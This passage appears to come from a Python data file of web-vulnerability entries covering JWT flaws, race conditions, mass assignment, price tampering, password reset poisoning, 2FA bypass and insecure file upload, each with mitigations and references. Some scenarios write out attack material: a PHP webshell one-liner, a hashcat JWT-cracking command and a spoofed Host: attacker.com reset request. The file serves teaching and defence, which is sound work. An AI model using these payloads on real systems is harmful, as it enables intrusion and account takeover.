            "X-Content-Type-Options enables MIME sniffing attacks, and absent Referrer-Policy leaks sensitive "
            "URL parameters to third-party sites."
        ),
        "mitigations": [
            "Set Strict-Transport-Security: max-age=31536000; includeSubDomains; preload on all HTTPS responses.",
            "Implement a Content-Security-Policy with a restrictive default-src 'self' and explicit allowlists.",
            "Set X-Frame-Options: DENY or use CSP frame-ancestors 'none'.",
            "Set X-Content-Type-Options: nosniff to prevent MIME type sniffing.",
            "Set Referrer-Policy: strict-origin-when-cross-origin and review Permissions-Policy to disable unused browser APIs.",
        ],
        "cwe_ids": ["CWE-693", "CWE-16"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://owasp.org/www-project-secure-headers/"],
    },

    # -------------------------------------------------------------------------
    # JWT Vulnerabilities
    # -------------------------------------------------------------------------
    {
        "slug": "jwt-vulnerabilities",
        "title": "JWT Vulnerabilities",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "jwt", "authentication"],
        "description": (
            "JSON Web Tokens (JWTs) are widely used for stateless authentication, but numerous implementation flaws "
            "can allow attackers to forge tokens. Vulnerabilities arise from the algorithm confusion attack (accepting "
            "alg:none or switching from RS256 to HS256), weak secret keys that can be brute-forced, insecure kid "
            "parameter handling enabling SQL injection, improper signature verification (accepting unsigned tokens), "
            "and missing expiry validation. JWT vulnerabilities frequently lead to authentication bypass or privilege "
            "escalation."
        ),
        "impact": (
            "JWT vulnerabilities typically enable authentication bypass and privilege escalation, allowing an attacker "
            "to forge tokens claiming any user identity or role. The impact ranges from account takeover to full "
            "administrative compromise depending on the claims available in the token."
        ),
        "mitigations": [
            "Enforce a strict algorithm allowlist server-side — never accept alg:none or unexpected algorithm changes.",
            "Use strong, randomly generated secrets (256+ bits) for HMAC-signed JWTs and rotate them periodically.",
            "Validate all JWT claims: iss, aud, exp, nbf — reject tokens missing required claims.",
            "Use asymmetric algorithms (RS256, ES256) for JWTs that must be verified by multiple parties.",
            "Parameterise any database queries that use the kid header value to prevent SQL/path injection.",
        ],
        "cwe_ids": ["CWE-347", "CWE-327"],
        "owasp_refs": ["OWASP A02:2021 - Cryptographic Failures", "OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": ["CVE-2015-9235"],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/jwt"],
    },
    {
        "slug": "jwt-alg-none",
        "title": "JWT Algorithm Confusion — alg:none",
        "parent_slug": "jwt-vulnerabilities",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "jwt", "authentication", "bypass"],
        "description": (
            "The alg:none attack exploits JWT libraries that honour the algorithm value specified in the token header. "
            "When the server accepts alg:none, it processes the token without verifying any signature, allowing an "
            "attacker to create an unsigned token with arbitrary claims. The attacker modifies the header to set "
            "alg to 'none', modifies the payload (e.g., changes role to admin), and removes the signature — producing "
            "a valid unsigned JWT that the server accepts. This was a real vulnerability in multiple JWT libraries."
        ),
        "impact": (
            "Complete authentication bypass and arbitrary privilege escalation. An attacker can impersonate any user "
            "or claim any role by creating unsigned tokens with chosen claims. No server secrets or cryptographic "
            "attacks are required."
        ),
        "mitigations": [
            "Specify the expected algorithm explicitly when verifying JWTs — never allow the token header to dictate the algorithm.",
            "Use JWT libraries that do not support alg:none by default (most modern libraries after 2015 patch this).",
            "Keep JWT library versions updated — this vulnerability was patched in most mainstream libraries.",
            "Implement a token algorithm allowlist and reject tokens with unexpected alg values.",
            "Audit all JWT verification code paths to ensure signature verification cannot be bypassed.",
        ],
        "cwe_ids": ["CWE-347"],
        "owasp_refs": ["OWASP A02:2021 - Cryptographic Failures"],
        "cve_ids": ["CVE-2015-9235"],
        "scenario": (
            "A token with header: {alg: HS256} and payload: {role: user} is modified to "
            "{alg: none} header and {role: admin} payload with an empty signature. "
            "The server's vulnerable JWT library skips signature verification for alg:none and grants admin access."
        ),
        "references": ["https://portswigger.net/web-security/jwt#accepting-tokens-with-no-signature"],
    },
    {
        "slug": "jwt-weak-secret",
        "title": "JWT Weak HMAC Secret (Brute Force)",
        "parent_slug": "jwt-vulnerabilities",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "jwt", "cryptography", "brute-force"],
        "description": (
            "When a JWT is signed with HMAC (HS256/HS384/HS512) using a short or guessable secret key, an attacker "
            "who obtains a valid JWT can brute-force the signing secret offline using tools like hashcat or jwt_tool. "
            "Common weak secrets include 'secret', 'password', application names, or short random strings under "
            "10 characters. Once the secret is recovered, the attacker can forge arbitrary tokens signed with the "
            "same secret, impersonating any user."
        ),
        "impact": (
            "Recovery of the JWT signing secret enables unlimited token forgery, allowing the attacker to impersonate "
            "any user including administrators, create tokens with arbitrary expiry, and completely undermine "
            "the application's authentication model."
        ),
        "mitigations": [
            "Use cryptographically random secrets of at least 256 bits (32 bytes) generated by a CSPRNG.",
            "Store JWT secrets in a secrets management system (AWS Secrets Manager, Vault) — never hardcode in source.",
            "Prefer asymmetric algorithms (RS256, ES256) where the private key never needs to be shared.",
            "Rotate JWT signing secrets periodically and immediately upon suspected compromise.",
            "Implement token revocation (via JTI claims and a revocation store) to invalidate compromised tokens.",
        ],
        "cwe_ids": ["CWE-327", "CWE-521"],
        "owasp_refs": ["OWASP A02:2021 - Cryptographic Failures"],
        "cve_ids": [],
        "scenario": (
            "An attacker obtains a valid JWT and runs: hashcat -a 0 -m 16500 token.txt wordlist.txt "
            "The secret 'mysecret' is cracked in seconds. The attacker forges a new token with sub:admin "
            "signed with the recovered secret and gains administrative access."
        ),
        "references": ["https://portswigger.net/web-security/jwt#brute-forcing-secret-keys"],
    },

    # -------------------------------------------------------------------------
    # Race Condition
    # -------------------------------------------------------------------------
    {
        "slug": "race-condition",
        "title": "Race Condition",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "race-condition", "time-of-check"],
        "description": (
            "Race conditions in web applications occur when a sequence of operations that should be atomic is interrupted "
            "between the check (read) and the action (write), allowing concurrent requests to exploit the intermediate "
            "state. Common scenarios include redeeming a single-use coupon code multiple times, making simultaneous "
            "withdrawals that collectively exceed a balance limit, claiming a unique username twice, and bypassing "
            "rate limits through parallel requests. Modern HTTP/2 server push enables precise timing of concurrent "
            "requests to hit the vulnerable window."
        ),
        "impact": (
            "Race conditions can lead to financial fraud (overdrafts, double spending), resource exhaustion (consuming "
            "promotional codes or credits multiple times), data corruption from concurrent writes, and bypassing "
            "single-use security controls such as TOTP codes or password reset tokens."
        ),
        "mitigations": [
            "Use database-level atomic operations and proper transaction isolation levels (SERIALIZABLE) for operations involving shared state.",
            "Apply pessimistic locking (SELECT FOR UPDATE) or optimistic locking (version columns) on critical records.",
            "Implement idempotency keys for critical operations — reject duplicate requests with the same key.",
            "Use Redis SETNX or database UNIQUE constraints to enforce single-use token consumption atomically.",
            "Test for race conditions using Burp Suite's Turbo Intruder with HTTP/2 single-packet attacks.",
        ],
        "cwe_ids": ["CWE-362", "CWE-367"],
        "owasp_refs": ["OWASP A04:2021 - Insecure Design"],
        "cve_ids": [],
        "scenario": (
            "A gift card redemption endpoint checks if the card is unused, then marks it used. "
            "An attacker sends 50 concurrent requests with the same card code using HTTP/2 single-packet attack. "
            "10 requests hit the check before any write completes, all see 'unused', and $500 is credited 10 times."
        ),
        "references": ["https://portswigger.net/research/smashing-the-state-machine"],
    },

    # -------------------------------------------------------------------------
    # Mass Assignment
    # -------------------------------------------------------------------------
    {
        "slug": "mass-assignment",
        "title": "Mass Assignment",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "access-control"],
        "description": (
            "Mass assignment occurs when an application automatically binds user-supplied request parameters to "
            "internal model attributes without filtering which attributes are allowed to be set. Frameworks like "
            "Rails, Spring, and Django ORM offer convenience methods that map request body fields directly to model "
            "fields. If the allowed fields are not explicitly restricted, an attacker can set privileged attributes "
            "such as role, isAdmin, balance, or verified that should not be user-modifiable."
        ),
        "impact": (
            "Mass assignment commonly leads to privilege escalation (setting role=admin or isAdmin=true), financial "
            "manipulation (setting account balance), bypassing verification requirements (verified=true), and "
            "unauthorised modification of other users' attributes if combined with IDOR."
        ),
        "mitigations": [
            "Define explicit allowlists (permitted attributes) for mass assignment — never use wildcard or permit-all patterns.",
            "Use dedicated input DTOs or request objects that only expose allowed fields, separate from internal models.",
            "Apply read-only constraints on sensitive model attributes (role, balance, verified) at the ORM level.",
            "Review all controller/endpoint code that accepts and persists request body data for unintended field binding.",
            "Use a schema validation layer (JSON Schema, Pydantic) that explicitly defines and validates allowed input fields.",
        ],
        "cwe_ids": ["CWE-915"],
        "owasp_refs": ["OWASP A04:2021 - Insecure Design", "OWASP API3:2023 - Broken Object Property Level Authorization"],
        "cve_ids": ["CVE-2012-2539"],
        "scenario": (
            "A profile update endpoint accepts JSON and passes it directly to User.update(request.json). "
            "An attacker adds {\"role\": \"admin\"} to their update request — the role field is bound and persisted, "
            "granting them administrative privileges."
        ),
        "references": ["https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html"],
    },

    # -------------------------------------------------------------------------
    # Business Logic
    # -------------------------------------------------------------------------
    {
        "slug": "business-logic-price-tampering",
        "title": "Business Logic — Price Tampering",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "business-logic"],
        "description": (
            "Price tampering occurs when an e-commerce or payment application trusts client-supplied price or quantity "
            "values rather than recalculating them server-side from authoritative data. An attacker manipulates hidden "
            "form fields, request parameters, or JSON body values representing item price, discount amount, or total "
            "cost. The server processes the manipulated value without comparing it to the stored price, allowing "
            "items to be purchased at attacker-chosen prices including negative values or zero."
        ),
        "impact": (
            "Financial loss through purchase of goods or services at manipulated prices, potentially at zero or negative "
            "cost. In severe cases, negative price manipulation can result in credit being applied to attacker accounts, "
            "causing direct monetary loss to the organisation."
        ),
        "mitigations": [
            "Always calculate prices, discounts, and totals server-side from authoritative data — never trust client-supplied amounts.",
            "Validate that submitted order totals match server-calculated totals before processing payment.",
            "Implement server-side cart state — store cart contents server-side by session rather than trusting client-side representations.",
            "Apply minimum price validation and reject any negative, zero, or anomalously low values.",
            "Log all price discrepancies between submitted and calculated values for fraud detection.",
        ],
        "cwe_ids": ["CWE-602", "CWE-840"],
        "owasp_refs": ["OWASP A04:2021 - Insecure Design"],
        "cve_ids": [],
        "scenario": (
            "A checkout POST request contains: {item_id: 42, price: 299.99, qty: 1}. "
            "An attacker intercepts and modifies: {item_id: 42, price: 0.01, qty: 1}. "
            "The server processes the attacker-supplied price, charging $0.01 for a $300 item."
        ),
        "references": ["https://portswigger.net/web-security/logic-flaws"],
    },

    # -------------------------------------------------------------------------
    # Scenario-Based: Session not invalidated post password change
    # -------------------------------------------------------------------------
    {
        "slug": "scenario-session-not-invalidated-post-password-change",
        "title": "Session Not Invalidated After Password Change",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "session-management", "scenario"],
        "description": (
            "When a user changes their password, the application should immediately invalidate all existing sessions "
            "to prevent continued access by an attacker who previously obtained a session token. Many applications "
            "only change the stored password without revoking active sessions, meaning a session hijacked before the "
            "password change remains valid indefinitely. This also applies to password reset flows — sessions active "
            "during a reset should be revoked server-side."
        ),
        "impact": (
            "An attacker who has hijacked a session (via XSS, network sniffing, or credential theft) retains "
            "persistent access even after the victim changes their password. This completely undermines the user's "
            "ability to terminate unauthorised access through the only self-service security action available to them."
        ),
        "mitigations": [
            "Invalidate all active sessions server-side immediately upon password change.",
            "Rotate the session token on password change even if existing sessions are not fully invalidated.",
            "Issue a new session token to the current session post-password change while revoking all others.",
            "Implement a 'log out all other devices' function users can trigger manually.",
            "Store session metadata (created_at, last_password_change) and reject sessions predating the latest password change.",
        ],
        "cwe_ids": ["CWE-613", "CWE-384"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "Attacker steals User A's session cookie via XSS. User A notices suspicious activity and changes their password. "
            "The attacker's stolen session cookie remains valid — they continue browsing the account because the server "
            "never invalidated old sessions on password change. The victim believes they are now safe but the attacker persists."
        ),
        "references": ["https://owasp.org/www-community/attacks/Session_hijacking_attack"],
    },

    # -------------------------------------------------------------------------
    # Scenario: Password Reset Poisoning
    # -------------------------------------------------------------------------
    {
        "slug": "scenario-password-reset-poisoning",
        "title": "Password Reset Poisoning",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "bugbounty", "password-reset", "scenario", "account-takeover"],
        "description": (
            "Password reset poisoning occurs when an application generates password reset links using a host value "
            "derived from attacker-controllable HTTP headers (Host, X-Forwarded-Host, X-Original-URL) rather than "
            "a hardcoded application domain. An attacker requests a password reset for the victim's account while "
            "injecting a malicious Host header pointing to their own server. The application sends the victim a "
            "legitimate-looking reset email containing a link to the attacker's server, and when the victim clicks "
            "it, the reset token is leaked to the attacker."
        ),
        "impact": (
            "Account takeover — the attacker receives the victim's password reset token and uses it to set a new "
            "password and gain full access to the victim's account. This attack is particularly effective because "
            "the email appears to originate legitimately from the application domain."
        ),
        "mitigations": [
            "Use a hardcoded application base URL for password reset link generation — never derive the host from request headers.",
            "If dynamic host is required, validate the Host header against a strict allowlist of permitted application domains.",
            "Implement single-use, time-limited reset tokens (max 15 minutes) that are invalidated after first use.",
            "Log and alert on Host header values that don't match expected application domains in password reset flows.",
            "Send reset confirmation emails to the address on file, not to a user-specified one at reset time.",
        ],
        "cwe_ids": ["CWE-640", "CWE-807"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "Attacker sends POST /forgot-password with body email=victim@example.com and header Host: attacker.com. "
            "The application generates: https://attacker.com/reset?token=abc123 and emails it to victim@example.com. "
            "The victim clicks the link, the token is sent to attacker.com, and the attacker resets the victim's password."
        ),
        "references": ["https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning"],
    },

    # -------------------------------------------------------------------------
    # Scenario: 2FA Bypass
    # -------------------------------------------------------------------------
    {
        "slug": "scenario-2fa-bypass",
        "title": "Two-Factor Authentication (2FA) Bypass",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "authentication", "2fa", "scenario"],
        "description": (
            "2FA bypass vulnerabilities exist when the application's multi-factor authentication implementation can "
            "be circumvented without completing the second factor. Common bypass techniques include: directly browsing "
            "to authenticated pages after the first factor (no server-side state check for MFA completion), response "
            "manipulation (changing a 'false' MFA verification response to 'true'), CSRF on the MFA submission endpoint, "
            "brute-forcing short numeric OTP codes without rate limiting, and SIM swapping against SMS-based 2FA."
        ),
        "impact": (
            "2FA bypass completely negates the protection intended by multi-factor authentication. An attacker with "
            "only the first factor (stolen password) can gain full authenticated access, rendering the 2FA investment "
            "useless against credential theft attacks."
        ),
        "mitigations": [
            "Enforce server-side session state that tracks MFA completion — prevent access to authenticated resources until all factors are verified.",
            "Implement rate limiting and lockout on OTP submission — maximum 5 attempts, then require re-authentication.",
            "Use time-based OTPs (TOTP) with a short validity window (30 seconds) rather than SMS which is vulnerable to SIM swap.",
            "Never trust client-side MFA verification status — validate server-side on every protected resource request.",
            "Audit all authenticated routes to confirm they check full MFA completion, not just first-factor authentication.",
        ],
        "cwe_ids": ["CWE-287", "CWE-308"],
        "owasp_refs": ["OWASP A07:2021 - Identification and Authentication Failures"],
        "cve_ids": [],
        "scenario": (
            "After entering valid credentials, the user is redirected to /verify-otp. "
            "An attacker with stolen credentials skips directly to /dashboard — the server only checks for a valid "
            "session cookie (issued after first-factor auth), not whether OTP verification was completed. "
            "Full access is granted without the second factor."
        ),
        "references": ["https://portswigger.net/web-security/authentication/multi-factor"],
    },

    # -------------------------------------------------------------------------
    # Scenario: Insecure File Upload
    # -------------------------------------------------------------------------
    {
        "slug": "scenario-insecure-file-upload",
        "title": "Insecure File Upload",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "file-upload", "rce", "scenario"],
        "description": (
            "Insecure file upload vulnerabilities arise when an application accepts file uploads without adequately "
            "validating file type, content, and storage location. An attacker can upload a webshell (PHP, JSP, ASPX) "
            "to a web-accessible directory and then access it via the browser to execute arbitrary commands. Even "
            "without direct webshell execution, uploaded files can contain XSS payloads in SVG/HTML files, "
            "exploitable EXIF data, or malicious content that exploits server-side processing libraries."
        ),
        "impact": (
            "Webshell upload leads to full remote code execution on the web server. Even without execution, malicious "
            "uploads enable stored XSS (SVG payloads), server-side processing vulnerabilities (ImageMagick exploit, "
            "XXE in XML/SVG), and content hosting for phishing or malware distribution."
        ),
        "mitigations": [
            "Validate file type using magic bytes / content inspection, not only the Content-Type header or file extension.",
            "Rename uploaded files to random names and remove original extensions before storage.",
            "Store uploaded files outside the web root or in a separate domain/storage service (S3) — never execute uploaded content.",
            "Disable execution of scripts in upload directories via web server configuration (php_flag engine off, Options -ExecCGI).",
            "Process uploaded images through a conversion library to strip metadata and neutralise embedded payloads.",
        ],
        "cwe_ids": ["CWE-434"],
        "owasp_refs": ["OWASP A04:2021 - Insecure Design"],
        "cve_ids": [],
        "scenario": (
            "A profile photo upload accepts any file. An attacker uploads shell.php containing <?php system($_GET['cmd']); ?> "
            "as a JPEG with Content-Type: image/jpeg. The file is stored at /uploads/shell.php. "
            "The attacker browses to /uploads/shell.php?cmd=id — the server executes the PHP and returns 'www-data'."
        ),
        "references": ["https://portswigger.net/web-security/file-upload"],
    },
]
